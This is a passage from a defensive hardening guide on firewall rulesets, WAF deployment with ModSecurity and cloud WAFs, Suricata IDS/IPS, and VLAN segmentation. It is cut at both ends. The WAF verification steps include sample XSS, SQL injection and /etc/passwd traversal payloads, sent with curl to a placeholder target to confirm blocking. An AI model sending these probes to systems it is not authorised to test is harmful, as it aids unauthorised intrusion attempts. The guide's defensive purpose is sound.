iptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT

# Drop invalid packets before they hit any ACCEPT rule
iptables -A INPUT -m conntrack --ctstate INVALID -j DROP

# Allow ICMP (ping) — drop if you want full stealth, but breaks diagnostics
iptables -A INPUT -p icmp --icmp-type echo-request -j ACCEPT

# Allow SSH (port 22) — with rate limiting to block brute force
# Rate limit: max 4 new connections per 60 seconds per source IP
iptables -A INPUT -p tcp --dport 22 -m conntrack --ctstate NEW \
    -m recent --set --name SSH --rsource
iptables -A INPUT -p tcp --dport 22 -m conntrack --ctstate NEW \
    -m recent --update --seconds 60 --hitcount 4 --name SSH --rsource -j DROP
iptables -A INPUT -p tcp --dport 22 -j ACCEPT

# Allow web traffic
iptables -A INPUT -p tcp --dport 80 -j ACCEPT
iptables -A INPUT -p tcp --dport 443 -j ACCEPT

# Log dropped packets (limit to 5/min to avoid log flooding)
iptables -A INPUT -m limit --limit 5/min -j LOG \
    --log-prefix "iptables-dropped: " --log-level 4
iptables -A INPUT -j DROP

# Persist rules (Debian/Ubuntu)
apt install iptables-persistent -y
netfilter-persistent save

# Persist rules (RHEL/CentOS)
service iptables save
```

#### Linux — nftables (modern systems, kernel 3.13+)

```bash
# /etc/nftables.conf — complete hardened ruleset
cat > /etc/nftables.conf << 'EOF'
#!/usr/sbin/nft -f
flush ruleset

table inet filter {
    chain input {
        type filter hook input priority 0; policy drop;

        # Loopback
        iifname lo accept

        # Stateful — established/related
        ct state established,related accept

        # Drop invalid
        ct state invalid drop

        # ICMP
        ip protocol icmp accept
        ip6 nexthdr icmpv6 accept

        # SSH with rate limiting (4 new connections per 60s per source)
        tcp dport 22 ct state new \
            limit rate over 4/minute burst 5 packets drop
        tcp dport 22 accept

        # HTTP/HTTPS
        tcp dport { 80, 443 } accept

        # Log and drop everything else
        limit rate 5/minute log prefix "nft-dropped: " level warn
        drop
    }

    chain forward {
        type filter hook forward priority 0; policy drop;
    }

    chain output {
        type filter hook output priority 0; policy accept;
    }
}
EOF

# Enable and start
systemctl enable nftables
systemctl start nftables
nft list ruleset   # verify
```

#### Linux — UFW (Ubuntu/Debian frontend)

```bash
# Reset to clean state
ufw --force reset

# Default deny incoming, allow outgoing
ufw default deny incoming
ufw default allow outgoing

# Allow SSH with rate limiting (built into UFW)
ufw limit ssh comment "SSH rate-limited"

# Allow web
ufw allow 80/tcp
ufw allow 443/tcp

# Enable
ufw --force enable
ufw status verbose

# Optional: enable logging
ufw logging on
# Logs go to /var/log/ufw.log
```

#### Linux — OUTPUT filtering (often skipped, catches exfiltration)

```bash
# Restrict outbound to only what the server needs
# Example: web server that only needs to reach its DB and external HTTPS
iptables -P OUTPUT DROP

# Allow loopback and established
iptables -A OUTPUT -o lo -j ACCEPT
iptables -A OUTPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT

# Allow DNS (required for hostname resolution)
iptables -A OUTPUT -p udp --dport 53 -j ACCEPT
iptables -A OUTPUT -p tcp --dport 53 -j ACCEPT

# Allow outbound HTTPS (for updates, APIs)
iptables -A OUTPUT -p tcp --dport 443 -j ACCEPT

# Allow outbound HTTP (for package managers — restrict if possible)
iptables -A OUTPUT -p tcp --dport 80 -j ACCEPT

# Allow NTP
iptables -A OUTPUT -p udp --dport 123 -j ACCEPT

# Allow outbound to specific DB server only (replace with actual IP)
iptables -A OUTPUT -p tcp -d 10.0.1.50 --dport 5432 -j ACCEPT

# Log and drop everything else outbound
iptables -A OUTPUT -m limit --limit 3/min -j LOG \
    --log-prefix "iptables-out-dropped: " --log-level 4
iptables -A OUTPUT -j DROP
```

#### Windows Defender Firewall — PowerShell

```powershell
# Set default DENY on all inbound for all profiles
Set-NetFirewallProfile -Profile Domain,Private,Public -DefaultInboundAction Block

# Verify
Get-NetFirewallProfile | Select-Object Name, DefaultInboundAction

# Remove dangerous catch-all allow rules (audit first)
# Find rules with no RemoteAddress restriction that you don't recognize
Get-NetFirewallRule -Direction Inbound -Action Allow -Enabled True |
    Where-Object { (Get-NetFirewallAddressFilter -AssociatedNetFirewallRule $_).RemoteAddress -eq 'Any' } |
    Select-Object DisplayName, Description

# Allow RDP only from specific management subnet
New-NetFirewallRule -DisplayName "RDP - Management Only" `
    -Direction Inbound -Protocol TCP -LocalPort 3389 `
    -RemoteAddress "10.0.10.0/24" -Action Allow -Profile Domain

# Allow WinRM from management subnet only
New-NetFirewallRule -DisplayName "WinRM - Management Only" `
    -Direction Inbound -Protocol TCP -LocalPort 5985,5986 `
    -RemoteAddress "10.0.10.0/24" -Action Allow

# Enable firewall logging (dropped packets)
Set-NetFirewallProfile -Profile Domain,Private,Public `
    -LogDropped True `
    -LogFileName "%systemroot%\system32\LogFiles\Firewall\pfirewall.log" `
    -LogMaxSizeKilobytes 4096

# Audit: export all rules to CSV for review
Get-NetFirewallRule | Select-Object DisplayName, Direction, Action, Enabled, Profile |
    Export-Csv -Path C:\firewall_audit.csv -NoTypeInformation
```

### Common Mistakes

- **INPUT chain default ACCEPT** — the most common error. If you add no rules, all inbound traffic passes.
- **No OUTPUT filtering** — allows malware, compromised apps, and backdoors to phone home freely.
- **FORWARD chain default ACCEPT** — on multi-homed servers, allows the host to route traffic between networks it should not bridge.
- **Rules not persisted** — after reboot, all iptables rules are wiped unless saved with `netfilter-persistent` or equivalent.
- **Allowing 0.0.0.0/0 for admin ports** — SSH, RDP, WinRM should be restricted to known management IPs, not the entire internet.
- **Rate limiting SSH but not other services** — HTTP login endpoints, APIs, and admin panels need rate limiting too (handled at application or WAF layer, but firewall is the backstop).

### Verification

```bash
# Linux — confirm default policy is DROP
iptables -nvL | grep "Chain INPUT"
# Expected: Chain INPUT (policy DROP X packets, Y bytes)

# Test from an external host: port scan should show filtered/closed on all non-whitelisted ports
nmap -sS -p 1-65535 <target-ip>

# Confirm SSH rate limiting works
# From test host: attempt rapid connections
for i in {1..10}; do ssh user@target "echo $i" 2>&1; done
# After 4 within 60s: Connection refused or timeout

# Confirm dropped packets are being logged
tail -f /var/log/kern.log | grep iptables-dropped
# Trigger a blocked connection from another host, confirm log entry appears

# Windows
Get-NetFirewallProfile | Select-Object Name, DefaultInboundAction, LogDropped
# Both should show Block and True
```

### Tools
`iptables`, `nftables` / `nft`, `ufw`, `netfilter-persistent`, `ss`, `netstat`, `nmap` (for verification from external host), PowerShell `NetSecurity` module (Windows)

---

## 65. Web Application Firewall (WAF) Deployment

### What it is
A Web Application Firewall inspects HTTP/HTTPS traffic at layer 7 and blocks requests matching known attack patterns — SQL injection, XSS, local/remote file inclusion, directory traversal, scanner signatures, and protocol anomalies. A WAF operates in two modes: **detection mode** (logs matches, allows traffic through — use during initial tuning) and **blocking mode** (blocks matched requests — production state). The OWASP Core Rule Set (CRS) is the standard open-source ruleset, maintained at `coreruleset.org`, used with ModSecurity (open-source WAF engine for Apache/nginx/IIS). Cloud providers offer managed WAFs (Cloudflare WAF, AWS WAF, Azure Application Gateway WAF) that shift the maintenance burden upstream but require careful rule configuration to avoid false positives breaking legitimate traffic.

### Impact
Without a WAF: automated scanners enumerate vulnerabilities unimpeded, SQLi and XSS payloads reach application code where a single missed parameterization is exploitable, web shells upload undetected, path traversal payloads reach the filesystem. A WAF does not replace application-level fixes but provides defense-in-depth — attackers must bypass both.

### Detection

```bash
# Check if ModSecurity is installed
nginx -V 2>&1 | grep modsec         # nginx
apachectl -M 2>&1 | grep security   # Apache

# Check if CRS is installed
ls /etc/nginx/modsec/coreruleset/   # typical nginx location
ls /etc/apache2/modsecurity-crs/    # typical Apache location

# Check ModSecurity mode
grep -r "SecRuleEngine" /etc/nginx/modsec/ /etc/apache2/conf-available/
# Detection mode = "SecRuleEngine DetectionOnly"
# Blocking mode  = "SecRuleEngine On"

# Test with a basic XSS payload — should be blocked in On mode
curl -s "https://target.com/?q=<script>alert(1)</script>" -o /dev/null -w "%{http_code}"
# Expected in blocking mode: 403
# Expected in detection only: 200 (but logged)
```

### Remediation

#### ModSecurity + OWASP CRS on nginx (Ubuntu/Debian)

```bash
# Install ModSecurity for nginx
apt update && apt install -y nginx libnginx-mod-http-modsecurity

# Install OWASP Core Rule Set
cd /etc/nginx/
mkdir -p modsec
cd modsec

# Get CRS (latest stable)
wget https://github.com/coreruleset/coreruleset/archive/refs/tags/v3.3.5.tar.gz
tar xzf v3.3.5.tar.gz
mv coreruleset-3.3.5 coreruleset

# Copy recommended config
cp coreruleset/crs-setup.conf.example coreruleset/crs-setup.conf

# Copy ModSecurity recommended config
cp /usr/share/modsecurity-crs/modsecurity.conf-recommended /etc/nginx/modsec/modsecurity.conf

# Create main include file
cat > /etc/nginx/modsec/main.conf << 'EOF'
Include /etc/nginx/modsec/modsecurity.conf
Include /etc/nginx/modsec/coreruleset/crs-setup.conf
Include /etc/nginx/modsec/coreruleset/rules/*.conf
EOF
```

**Start in detection mode — tune, then enable blocking:**
```bash
# /etc/nginx/modsec/modsecurity.conf — set detection mode first
sed -i 's/SecRuleEngine DetectionOnly/SecRuleEngine DetectionOnly/' /etc/nginx/modsec/modsecurity.conf
# (it should already be DetectionOnly in the recommended config)

# After tuning, switch to blocking:
sed -i 's/SecRuleEngine DetectionOnly/SecRuleEngine On/' /etc/nginx/modsec/modsecurity.conf
```

**nginx virtual host — enable ModSecurity:**
```nginx
# /etc/nginx/sites-available/your-app.conf
server {
    listen 443 ssl;
    server_name example.com;

    # Enable ModSecurity
    modsecurity on;
    modsecurity_rules_file /etc/nginx/modsec/main.conf;

    # ... rest of your config
    location / {
        proxy_pass http://127.0.0.1:8000;
    }
}
```

```bash
nginx -t && systemctl reload nginx
```

**Verify ModSec is running:**
```bash
# Check error log for ModSecurity startup message
grep -i modsecurity /var/log/nginx/error.log | head -5

# Test SQLi detection
curl "https://example.com/?id=1+UNION+SELECT+1,2,3--"
# Detection mode: 200 but log entry in /var/log/nginx/error.log with ModSecurity tag
# Blocking mode: 403

# Check ModSecurity audit log
tail -f /var/log/nginx/modsec_audit.log
```

#### CRS Tuning — Handling False Positives

```bash
# View what's triggering in detection mode
grep "ModSecurity" /var/log/nginx/error.log | grep "Rule" | awk -F'id "' '{print $2}' | cut -d'"' -f1 | sort | uniq -c | sort -rn
# This shows rule IDs firing most — investigate each before disabling

# Disable a specific rule globally (add to crs-setup.conf)
# Example: rule 942100 (SQL injection detection) causing FP on a specific parameter
echo 'SecRuleRemoveById 942100' >> /etc/nginx/modsec/coreruleset/crs-setup.conf

# Better: disable for specific URI only
cat >> /etc/nginx/modsec/coreruleset/crs-setup.conf << 'EOF'
# False positive: /api/search parameter uses SQL-like syntax legitimately
SecRule REQUEST_URI "@beginsWith /api/search" \
    "id:9999001,phase:1,pass,nolog,ctl:ruleRemoveById=942100"
EOF

# Disable for specific parameter only (most surgical)
SecRuleUpdateTargetById 942430 "!ARGS:legitimate_param"
```

**Key rule groups to always enable in CRS:**
```
REQUEST-941-APPLICATION-ATTACK-XSS.conf
REQUEST-942-APPLICATION-ATTACK-SQLI.conf
REQUEST-930-APPLICATION-ATTACK-LFI.conf      # Local File Inclusion
REQUEST-931-APPLICATION-ATTACK-RFI.conf      # Remote File Inclusion
REQUEST-932-APPLICATION-ATTACK-RCE.conf      # Remote Code Execution
REQUEST-913-SCANNER-DETECTION.conf           # Blocks Nikto, sqlmap, etc.
REQUEST-920-PROTOCOL-ENFORCEMENT.conf        # Protocol anomalies
```

#### Cloudflare WAF Configuration

```bash
# Via Cloudflare API — enable WAF for a zone
ZONE_ID="your_zone_id"
CF_TOKEN="your_api_token"

# Enable OWASP Core Ruleset (managed rule group)
curl -X PUT "https://api.cloudflare.com/client/v4/zones/${ZONE_ID}/rulesets/phases/http_request_firewall_managed/entrypoint" \
    -H "Authorization: Bearer ${CF_TOKEN}" \
    -H "Content-Type: application/json" \
    -d '{
      "rules": [
        {
          "action": "execute",
          "expression": "true",
          "action_parameters": {
            "id": "efb7b8c949ac4650a09736fc376e9aee"
          }
        }
      ]
    }'

# Cloudflare Rate Limiting (via dashboard or API)
# Create a rate limit rule: >100 requests/min from single IP to /login
curl -X POST "https://api.cloudflare.com/client/v4/zones/${ZONE_ID}/rate_limits" \
    -H "Authorization: Bearer ${CF_TOKEN}" \
    -H "Content-Type: application/json" \
    -d '{
      "match": {"request": {"url_pattern": "*/login*"}},
      "threshold": 100,
      "period": 60,
      "action": {"mode": "challenge", "timeout": 300},
      "enabled": true
    }'
```

**Cloudflare WAF dashboard settings to configure:**
- Security > WAF > Managed Rules: Enable "Cloudflare Managed Ruleset" and "OWASP Core Ruleset"
- Security > WAF > Managed Rules > OWASP: Set Paranoia Level 1 to start (increase after tuning)
- Security > Bot Management (Enterprise) or Bot Fight Mode (Free/Pro)
- Security > Settings: Enable "Browser Integrity Check" and "Hotlink Protection"

#### AWS WAF — Web ACL Setup

```bash
# AWS CLI — create Web ACL with managed rule groups
aws wafv2 create-web-acl \
    --name "production-waf" \
    --scope REGIONAL \
    --default-action Allow={} \
    --visibility-config SampledRequestsEnabled=true,CloudWatchMetricsEnabled=true,MetricName=ProductionWAF \
    --rules '[
        {
            "Name": "AWSManagedRulesCommonRuleSet",
            "Priority": 1,
            "OverrideAction": {"None": {}},
            "VisibilityConfig": {
                "SampledRequestsEnabled": true,
                "CloudWatchMetricsEnabled": true,
                "MetricName": "CommonRuleSet"
            },
            "Statement": {
                "ManagedRuleGroupStatement": {
                    "VendorName": "AWS",
                    "Name": "AWSManagedRulesCommonRuleSet"
                }
            }
        },
        {
            "Name": "AWSManagedRulesSQLiRuleSet",
            "Priority": 2,
            "OverrideAction": {"None": {}},
            "VisibilityConfig": {
                "SampledRequestsEnabled": true,
                "CloudWatchMetricsEnabled": true,
                "MetricName": "SQLiRuleSet"
            },
            "Statement": {
                "ManagedRuleGroupStatement": {
                    "VendorName": "AWS",
                    "Name": "AWSManagedRulesSQLiRuleSet"
                }
            }
        }
    ]' \
    --region ap-southeast-2

# Associate Web ACL with ALB
aws wafv2 associate-web-acl \
    --web-acl-arn "arn:aws:wafv2:region:account:regional/webacl/production-waf/id" \
    --resource-arn "arn:aws:elasticloadbalancing:region:account:loadbalancer/app/name/id"
```

**AWS WAF Managed Rule Groups to always enable:**
- `AWSManagedRulesCommonRuleSet` — general protection
- `AWSManagedRulesSQLiRuleSet` — SQL injection
- `AWSManagedRulesKnownBadInputsRuleSet` — Log4j, SSRF, path traversal
- `AWSManagedRulesBotControlRuleSet` — bot detection (additional cost)

### Verification

```bash
# Test WAF is blocking — use OWASP CRS test suite
git clone https://github.com/coreruleset/go-ftw
cd go-ftw
./ftw run --ruleset /etc/nginx/modsec/coreruleset/rules/

# Manual tests — all should return 403 in blocking mode
# SQLi
curl -s "https://target.com/page?id=1'+OR+'1'='1" -o /dev/null -w "%{http_code}\n"

# XSS
curl -s "https://target.com/search?q=<script>alert(1)</script>" -o /dev/null -w "%{http_code}\n"

# LFI
curl -s "https://target.com/file?name=../../../etc/passwd" -o /dev/null -w "%{http_code}\n"

# Scanner detection (sqlmap UA)
curl -s -A "sqlmap/1.0" "https://target.com/" -o /dev/null -w "%{http_code}\n"

# Expected: all return 403
```

### Tools
ModSecurity, OWASP Core Rule Set (CRS), nginx, Apache, Cloudflare WAF, AWS WAF, `go-ftw` (WAF testing), Burp Suite (false positive analysis)

---

## 66. IDS/IPS Deployment (Suricata)

### What it is
An Intrusion Detection System (IDS) monitors network traffic and logs alerts when traffic matches known-malicious signatures or behavioral anomalies — port scans, exploit attempts, C2 beaconing, credential brute force. An Intrusion Prevention System (IPS) operates inline and drops matched packets in addition to logging. Suricata is the primary open-source option, maintained by the Open Information Security Foundation (OISF). It is multi-threaded, supports IDS and IPS modes, outputs JSON (eve.json) for SIEM integration, and can use rules from Emerging Threats (ET Open — free), Proofpoint ET Pro (commercial), and community sources. Snort (Cisco) is the historical alternative but Suricata has largely replaced it for new deployments due to multi-threading and native JSON output.

### Impact
Without IDS/IPS: exploitation attempts are invisible until damage is done, lateral movement traffic within the network goes undetected, C2 channels operate unobserved, malware using known network signatures runs uncontested, compliance frameworks (PCI DSS, HIPAA, ISO 27001) require IDS and the gap is an audit finding.

### Detection

```bash
# Check if Suricata is installed
suricata --version 2>/dev/null || which suricata

# Check if it's running
systemctl status suricata

# Check if any IDS is active (alternative products)
systemctl status snort 2>/dev/null
systemctl status zeek 2>/dev/null

# Check if eve.json is being written (live activity indicator)
ls -la /var/log/suricata/
tail -5 /var/log/suricata/eve.json 2>/dev/null | python3 -m json.tool
```

### Remediation

#### Suricata Installation

```bash
# Ubuntu/Debian
add-apt-repository ppa:oisf/suricata-stable -y
apt update
apt install -y suricata suricata-update

# RHEL/CentOS/Rocky
dnf install -y epel-release
dnf install -y suricata

# Verify
suricata --version
```

#### Interface and Mode Configuration

```bash
# Identify the correct interface to monitor
ip link show
# Look for the interface with your public IP or internal network traffic

# Edit main config
nano /etc/suricata/suricata.yaml
```

**Key sections in suricata.yaml:**
```yaml
# /etc/suricata/suricata.yaml — critical settings

# Define your home network (Suricata uses this to classify traffic direction)
vars:
  address-groups:
    HOME_NET: "[10.0.0.0/8,172.16.0.0/12,192.168.0.0/16]"
    EXTERNAL_NET: "!$HOME_NET"
    HTTP_SERVERS: "$HOME_NET"
    SQL_SERVERS: "$HOME_NET"

# Interface for IDS mode (passive — AFPACKET)
af-packet:
  - interface: eth0
    cluster-id: 99
    cluster-type: cluster_flow
    defrag: yes
    use-mmap: yes
    tpacket-v3: yes

# Eve JSON output — structured logs for SIEM ingestion
outputs:
  - eve-log:
      enabled: yes
      filetype: regular
      filename: /var/log/suricata/eve.json
      types:
        - alert:
            payload: yes
            payload-printable: yes
            metadata: yes
        - http:
            extended: yes
        - dns:
        - tls:
            extended: yes
        - files:
            force-magic: yes
        - ssh:
        - stats:
            totals: yes
            threads: yes

# Threading — set to number of CPU cores
threading:
  set-cpu-affinity: no
  detect-thread-ratio: 1.0
```

#### IPS Mode (Inline — drops malicious packets)

```bash
# IPS requires nfqueue — Suricata receives packets from netfilter queue
# Add iptables rule to send traffic to Suricata's queue
iptables -I FORWARD -j NFQUEUE --queue-num 0
iptables -I INPUT -j NFQUEUE --queue-num 0
iptables -I OUTPUT -j NFQUEUE --queue-num 0

# Run Suricata in IPS mode (nfqueue)
suricata -c /etc/suricata/suricata.yaml -q 0

# Or configure systemd unit for IPS mode
# Edit /etc/default/suricata:
LISTENMODE=nfqueue
NFQUEUE=0
```

**IDS vs IPS decision:**
- Start with IDS mode. Run for 1–2 weeks. Review alerts. Tune false positives.
- Only switch to IPS mode after false positive rate is near zero.
- A misconfigured IPS can block legitimate traffic and cause outages.

#### Rule Sources — suricata-update

```bash
# suricata-update manages rule sources (replaces manual rule downloads)

# List available sources
suricata-update list-sources

# Enable Emerging Threats Open (free, good coverage)
suricata-update enable-source et/open

# Enable OISF traffic ID rules
suricata-update enable-source oisf/trafficid

# Fetch and install all enabled rules
suricata-update

# Rules installed to:
ls /var/lib/suricata/rules/

# Set up automatic daily rule updates (cron)
echo "0 2 * * * root /usr/bin/suricata-update && /usr/bin/systemctl reload suricata" \
    >> /etc/cron.d/suricata-update
```

**Key rule categories to enable (ET Open):**
```
emerging-exploit.rules          # Active exploits, CVE-specific
emerging-malware.rules          # Malware C2 signatures
emerging-scan.rules             # Port/vuln scanners (Nmap, masscan, Metasploit)
emerging-sql.rules              # SQL injection over network
emerging-web_server.rules       # Web server attacks (shellshock, etc.)
emerging-trojan.rules           # Known trojan/RAT traffic
emerging-botcc.rules            # Botnet C2 IP-based blocking
emerging-cins.rules             # CINS Army threat intel (bad IPs)
```

#### Disable Noisy/Irrelevant Rules

```bash
# /etc/suricata/disable.conf — rules to suppress (suricata-update reads this)
# Example: disable rules that fire on your own scanning tools
cat > /etc/suricata/disable.conf << 'EOF'
# Disable noisy rules by ID
# 2013504 - ET SCAN Nmap Scripting Engine User-Agent (internal scanners)
2013504
# Disable by group (use sparingly)
# group:emerging-info
EOF

# Modify thresholds for noisy rules
cat > /etc/suricata/threshold.conf << 'EOF'
# Suppress repeated alerts from same source (reduce noise)
suppress gen_id 1, sig_id 2013504, track by_src, ip 10.0.0.0/8
# Threshold: only alert after 10 occurrences in 60 seconds
threshold gen_id 1, sig_id 2010935, type threshold, track by_src, count 10, seconds 60
EOF
```

#### Testing — Verify Suricata Detects Known-Bad Traffic

```bash
# Test with eicar (anti-malware test file) over HTTP
curl -O http://www.eicar.org/download/eicar.com
# Suricata should alert: ET MALWARE EICAR test string

# Test with known-bad DNS request (use your own lab — point at controlled domain)
# Or use Suricata's built-in test mode with a PCAP
suricata -r /path/to/test.pcap -c /etc/suricata/suricata.yaml -l /tmp/suricata-test/
cat /tmp/suricata-test/eve.json | python3 -m json.tool | grep '"event_type":"alert"'

# Replay a PCAP with known exploits (Metasploitable traffic)
# Download PCAP: https://wiki.wireshark.org/SampleCaptures
suricata -r malware-sample.pcap -c /etc/suricata/suricata.yaml -l /tmp/pcap-test/
grep '"alert"' /tmp/pcap-test/eve.json | wc -l
```

#### Integration with ELK Stack

```bash
# Filebeat ships eve.json to Elasticsearch/Logstash
# Install Filebeat
curl -L -O https://artifacts.elastic.co/downloads/beats/filebeat/filebeat-8.12.0-amd64.deb
dpkg -i filebeat-8.12.0-amd64.deb

# /etc/filebeat/filebeat.yml — Suricata module
cat > /etc/filebeat/filebeat.yml << 'EOF'
filebeat.inputs:
  - type: log
    paths:
      - /var/log/suricata/eve.json
    json.keys_under_root: true
    json.add_error_key: true
    fields:
      source: suricata
    fields_under_root: true

output.elasticsearch:
  hosts: ["http://elk-server:9200"]
  index: "suricata-%{+yyyy.MM.dd}"
EOF

systemctl enable filebeat && systemctl start filebeat

# Or use the built-in Suricata Filebeat module
filebeat modules enable suricata
# Edit /etc/filebeat/modules.d/suricata.yml with your log path
```

#### Systemd Service

```bash
# Start and enable Suricata
systemctl enable suricata
systemctl start suricata
systemctl status suricata

# Watch live alerts
tail -f /var/log/suricata/eve.json | python3 -c "
import sys, json
for line in sys.stdin:
    try:
        e = json.loads(line)
        if e.get('event_type') == 'alert':
            print(f\"[{e['timestamp']}] {e['alert']['signature']} | {e.get('src_ip')} -> {e.get('dest_ip')}\")
    except: pass
"
```

### Verification

```bash
# Confirm Suricata is running and reading the interface
systemctl status suricata   # should show active (running)
suricata --dump-config | grep af-packet

# Confirm eve.json is being written with recent events
tail -1 /var/log/suricata/eve.json | python3 -m json.tool | grep timestamp

# Trigger a test alert: Nmap scan from another host
nmap -sS -p 22,80,443 <suricata-monitored-host>
# Check for alert in eve.json
grep "ET SCAN\|nmap" /var/log/suricata/eve.json | tail -5

# Check rule count loaded
suricatasc -c "ruleset-stats" /var/run/suricata/suricata-command.socket 2>/dev/null || \
    grep -c "^alert\|^drop" /var/lib/suricata/rules/suricata.rules
# Should be several thousand rules
```

### Tools
Suricata, `suricata-update`, Emerging Threats Open ruleset, Filebeat, Elasticsearch/Kibana (ELK), Snort (alternative), Zeek (behavioral analysis complement to Suricata), Wireshark/tcpdump (PCAP testing)

---

## 67. Network Segmentation and VLAN Implementation

### What it is
Network segmentation divides a flat network into isolated segments where traffic between segments is controlled by explicit firewall policy rather than flowing freely. VLANs (Virtual LANs, IEEE 802.1Q) implement segmentation at layer 2 — hosts in different VLANs cannot communicate without passing through a router or layer 3 switch, where access control lists (ACLs) enforce policy. Correct architecture routes inter-VLAN traffic through a dedicated firewall (stateful packet inspection), not via switch-level routing (which bypasses firewall inspection). Micro-segmentation extends this principle to individual workloads in cloud and data center environments. Zero trust architecture treats segmentation as the default — no implicit trust between any two network zones regardless of physical location.

### Impact
Without segmentation: a single compromised workstation has direct layer 2/3 access to servers, databases, and management infrastructure. Ransomware spreads across the flat network in minutes. An attacker who compromises a guest WiFi device can reach production servers. DMZ web servers can pivot directly to internal database servers. PCI DSS requires network segmentation for cardholder data environments — without it, the entire network is in scope.

### Detection

```bash
# Identify current network topology — are hosts on one flat /24 or segmented?
ip route show        # local host's routing table
ip addr show         # interface/VLAN configuration

# Check for VLAN interfaces (802.1Q sub-interfaces)
ip link show type vlan
cat /proc/net/vlan/config 2>/dev/null

# On a Linux router/firewall: check inter-VLAN routing rules
iptables -nvL FORWARD    # what traffic is permitted between segments?

# Nmap from workstation segment — can you reach server segment directly?
# This should be blocked if segmentation is working
nmap -sn 10.0.20.0/24    # scan server segment from workstation segment
# If hosts respond: segmentation is not working

# Check switch config (managed switch CLI — vendor-specific)
# Cisco IOS example:
# show vlan brief
# show interfaces trunk
```

### Remediation

#### VLAN Design — Reference Architecture

```
VLAN 10  — DMZ          10.0.10.0/24   Web servers, reverse proxies, mail gateways
VLAN 20  — Servers      10.0.20.0/24   App servers, databases, internal services
VLAN 30  — Workstations 10.0.30.0/24   Staff endpoints
VLAN 40  — Management   10.0.40.0/24   Network devices, OOB management, monitoring
VLAN 50  — IoT          10.0.50.0/24   Printers, cameras, smart devices
VLAN 60  — Guest        10.0.60.0/24   Guest WiFi — internet only, no internal access
```

**Inter-VLAN routing — always through firewall, not switch:**
```
Internet → Border Router → Firewall → [VLAN 10 DMZ]
                                    → [VLAN 20 Servers]  (firewall enforces ACLs)
                                    → [VLAN 30 Workstations]
                                    → [VLAN 40 Management]
```

#### Linux VLAN Configuration (router/firewall host)

```bash
# Create VLAN interfaces on a Linux firewall/router
# Assumes physical interface eth0 is the trunk from the switch

# Install VLAN utilities
apt install -y vlan
modprobe 8021q
echo "8021q" >> /etc/modules

# Create VLAN interfaces
ip link add link eth0 name eth0.10 type vlan id 10
ip link add link eth0 name eth0.20 type vlan id 20
ip link add link eth0 name eth0.30 type vlan id 30
ip link add link eth0 name eth0.40 type vlan id 40
ip link add link eth0 name eth0.60 type vlan id 60

# Assign IPs (gateway address for each VLAN)
ip addr add 10.0.10.1/24 dev eth0.10
ip addr add 10.0.20.1/24 dev eth0.20
ip addr add 10.0.30.1/24 dev eth0.30
ip addr add 10.0.40.1/24 dev eth0.40
ip addr add 10.0.60.1/24 dev eth0.60

# Bring up interfaces
ip link set eth0.10 up
ip link set eth0.20 up
ip link set eth0.30 up
ip link set eth0.40 up
ip link set eth0.60 up

# Persist in /etc/network/interfaces (Debian/Ubuntu)
cat >> /etc/network/interfaces << 'EOF'
auto eth0.10
iface eth0.10 inet static
    address 10.0.10.1
    netmask 255.255.255.0
    vlan-raw-device eth0

auto eth0.20
iface eth0.20 inet static
    address 10.0.20.1
    netmask 255.255.255.0
    vlan-raw-device eth0
EOF
```

#### Inter-VLAN ACL Rules (iptables on the Linux firewall)

```bash
# Enable IP forwarding
echo "net.ipv4.ip_forward = 1" >> /etc/sysctl.conf
sysctl -p

# Base FORWARD policy: DROP (default deny between all VLANs)
iptables -P FORWARD DROP

# Allow ESTABLISHED/RELATED (stateful — responses to permitted connections)
iptables -A FORWARD -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT

# --- DMZ (VLAN 10) rules ---
# Internet can reach DMZ (handled by INPUT rules + DNAT, not FORWARD for host-based FW)
# DMZ web servers can reach App servers on specific ports only
iptables -A FORWARD -i eth0.10 -o eth0.20 -p tcp --dport 8080 -j ACCEPT   # HTTP to app servers
iptables -A FORWARD -i eth0.10 -o eth0.20 -p tcp --dport 5432 -j ACCEPT   # Postgres (if needed)

# DMZ CANNOT reach workstations, management, or IoT
iptables -A FORWARD -i eth0.10 -o eth0.30 -j DROP
iptables -A FORWARD -i eth0.10 -o eth0.40 -j DROP
iptables -A FORWARD -i eth0.10 -o eth0.50 -j DROP

# --- Workstations (VLAN 30) rules ---
# Workstations can reach servers on specific ports
iptables -A FORWARD -i eth0.30 -o eth0.20 -p tcp --dport 443 -j ACCEPT
iptables -A FORWARD -i eth0.30 -o eth0.20 -p tcp --dport 22 -j ACCEPT

# Workstations CANNOT reach management network
iptables -A FORWARD -i eth0.30 -o eth0.40 -j DROP

# --- Management (VLAN 40) rules ---
# Management can reach everything (for admins)
iptables -A FORWARD -i eth0.40 -o eth0.10 -j ACCEPT
iptables -A FORWARD -i eth0.40 -o eth0.20 -j ACCEPT
iptables -A FORWARD -i eth0.40 -o eth0.30 -j ACCEPT
iptables -A FORWARD -i eth0.40 -o eth0.50 -j ACCEPT

# --- Guest (VLAN 60) rules ---
# Guest gets internet only — NO access to any internal VLAN
iptables -A FORWARD -i eth0.60 -o eth0.10 -j DROP
iptables -A FORWARD -i eth0.60 -o eth0.20 -j DROP
iptables -A FORWARD -i eth0.60 -o eth0.30 -j DROP
iptables -A FORWARD -i eth0.60 -o eth0.40 -j DROP
iptables -A FORWARD -i eth0.60 -o eth0.50 -j DROP
# Guest internet access: handled by NAT and WAN interface rules separately

# Log all FORWARD drops for audit
iptables -A FORWARD -m limit --limit 5/min -j LOG --log-prefix "fw-forward-drop: "

# Save
netfilter-persistent save
```

#### Cisco Switch VLAN Configuration (reference)

```
! Create VLANs
vlan 10
 name DMZ
vlan 20
 name Servers
vlan 30
 name Workstations
vlan 40
 name Management
vlan 60
 name Guest

! Access port (assigns single VLAN to port — for end devices)
interface GigabitEthernet0/1
 switchport mode access
 switchport access vlan 30
 spanning-tree portfast

! Trunk port (carries multiple VLANs — to firewall or other switches)
interface GigabitEthernet0/48
 switchport trunk encapsulation dot1q
 switchport mode trunk
 switchport trunk allowed vlan 10,20,30,40,60

! Disable routing on switch (force all inter-VLAN traffic through firewall)
no ip routing
```

#### Cloud Micro-segmentation (AWS example)

```bash
# AWS Security Groups — per-workload micro-segmentation
# Web tier SG: only accepts from internet on 443, and from LB
aws ec2 create-security-group \
    --group-name "sg-web-tier" \
    --description "Web tier — inbound 443 from internet only"

aws ec2 authorize-security-group-ingress \
    --group-name "sg-web-tier" \
    --protocol tcp --port 443 --cidr 0.0.0.0/0

# App tier SG: only accepts from web tier SG (not from internet)
aws ec2 create-security-group \
